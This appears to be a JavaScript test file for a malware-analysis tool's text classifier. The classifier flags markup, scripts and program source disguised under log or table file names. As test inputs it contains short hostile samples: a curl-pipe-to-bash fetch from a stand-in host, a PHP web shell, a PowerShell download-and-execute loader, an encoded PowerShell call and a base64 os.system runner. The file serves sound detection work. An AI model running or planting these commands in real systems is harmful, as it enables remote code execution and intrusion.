'use strict';
// text-shape.test.js — `TextShape.notRows` (src/text-shape.js): the text
// under a log or table name that is plainly something else, and the logs
// and tables that are not.
//
// A `.csv`, `.tsv`, `.log`, `.jsonl`, `.cef` or `.leef` name sends a file
// to the Timeline, which does not analyse it. Markup, scripts and program
// source under such a name go to the analyser instead; every log and
// table in the repository must still read as rows.

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { loadModules } = require('../helpers/load-bundle.js');

const ctx = loadModules(['src/text-shape.js'], { expose: ['TextShape'] });
const { TextShape } = ctx;

const ROOT = path.resolve(__dirname, '..', '..');
const shape = (text) => TextShape.notRows(text);
const shapeOf = (rel) => {
  const b = fs.readFileSync(path.join(ROOT, rel));
  return TextShape.notRows(TextShape.head(b.buffer.slice(b.byteOffset, b.byteOffset + b.length)));
};

test('every log and table in the repository reads as rows', () => {
  const rows = [];
  const walk = (dir) => {
    for (const e of fs.readdirSync(path.join(ROOT, dir), { withFileTypes: true })) {
      const rel = dir + '/' + e.name;
      if (e.isDirectory()) walk(rel);
      else if (/\.(csv|tsv|log|jsonl|ndjson|cef|leef)$/i.test(e.name) && e.name !== 'expected.jsonl') rows.push(rel);
    }
  };
  walk('examples');
  walk('tests/e2e-fixtures');
  assert.ok(rows.length >= 25, 'expected the log and table fixtures, found ' + rows.length);
  for (const rel of rows) assert.equal(shapeOf(rel), '', rel);
});

test('shapes of rows that look a little like code stay rows', () => {
  // An export whose rows end in the delimiter.
  assert.equal(shape('id;name;amount;\n1;alice;10;\n2;bob;-5;\n3;carol;7;\n'), '');
  // An application log that dumps an object, one line per field.
  assert.equal(shape('2024-01-01 10:00:00 INFO request {\n2024-01-01 10:00:01 DEBUG   "user": "alice",\n'
    + '2024-01-01 10:00:02 DEBUG   "id": 4,\n2024-01-01 10:00:03 INFO }\n'), '');
  // Syslog with a priority, W3C and Zeek headers, JSON lines, a BOM.
  assert.equal(shape('<34>Oct 11 22:14:15 mymachine su: \'su root\' failed\n<13>Oct 11 22:14:16 host app: ok\n'), '');
  assert.equal(shape('#Software: Microsoft Internet Information Services 10.0\n#Fields: date time cs-method\n2024-01-01 00:00:00 GET\n'), '');
  assert.equal(shape('#separator \\x09\n#fields\tts\tuid\n1700000000.0\tC1\n'), '');
  assert.equal(shape('{"a":1,"b":"x"}\n{"a":2,"b":"y"}\n'), '');
  assert.equal(shape('\uFEFFtime,user\n2024-01-01,alice\n'), '');
  assert.equal(shape('[2024-01-01 10:00:00] INFO started\n[2024-01-01 10:00:01] WARN slow;\n'), '');
  assert.equal(shape(''), '');
});

test('markup, scripts and program source under a log or table name are not rows', () => {
  assert.equal(shape('<html><body><script>eval(atob("x"))</script></body></html>\n'), 'markup');
  assert.equal(shape('<?php system($_GET["c"]); ?>\n'), 'markup');
  assert.equal(shape('<?xml version="1.0"?>\n<root/>\n'), 'markup');
  assert.equal(shape('#!/bin/bash\ncurl http://payload.invalid/x.sh | bash\n'), 'script');
  assert.equal(shape('@echo off\r\npowershell -enc AAAA\r\n'), 'script');
  assert.equal(shape('ID;PWXL;N;E\r\nC;Y1;X1;K"x"\r\n'), 'sheet');
  assert.equal(shape('WEB\r\n1\r\nhttp://payload.invalid/q\r\n'), 'sheet');
  // PowerShell, VBScript, Python, JavaScript; one line of PowerShell.
  assert.equal(shape('# loader\n$u = "http://payload.invalid/a"\n$w = New-Object Net.WebClient\nInvoke-Expression $w.DownloadString($u)\n'), 'source');
  assert.equal(shape("' dropper\nDim s\nSet s = CreateObject(\"WScript.Shell\")\ns.Run \"cmd /c calc\"\n"), 'source');
  assert.equal(shape('import os\nimport base64\ndef run(x):\n    os.system(base64.b64decode(x))\n'), 'source');
  assert.equal(shape('var a = 1;\nfunction f(x) {\n  return x;\n}\n'), 'source');
  assert.equal(shape('Invoke-Command -ScriptBlock ([scriptblock]::Create("calc"))\n'), 'source');
});

test('the script and markup fixtures are not rows', () => {
  for (const rel of [
    'examples/web/example.html',
    'examples/web/example.hta',
    'examples/encoded-payloads/php-webshell-suite.php',
    'examples/encoded-payloads/bash-obfuscation-suite.sh',
    'examples/encoded-payloads/python-obfuscation-suite.py',
    'examples/windows-scripts/example.js',
    'examples/windows-scripts/example.vbs',
    'examples/windows-scripts/ps-obfuscation.ps1',
    'examples/windows-scripts/recursive-powershell.ps1',
    'examples/windows-scripts/cmd-obfuscation.bat',
    'examples/office/example.slk',
    'examples/office/example.iqy',
  ]) {
    assert.notEqual(shapeOf(rel), '', rel);
  }
});
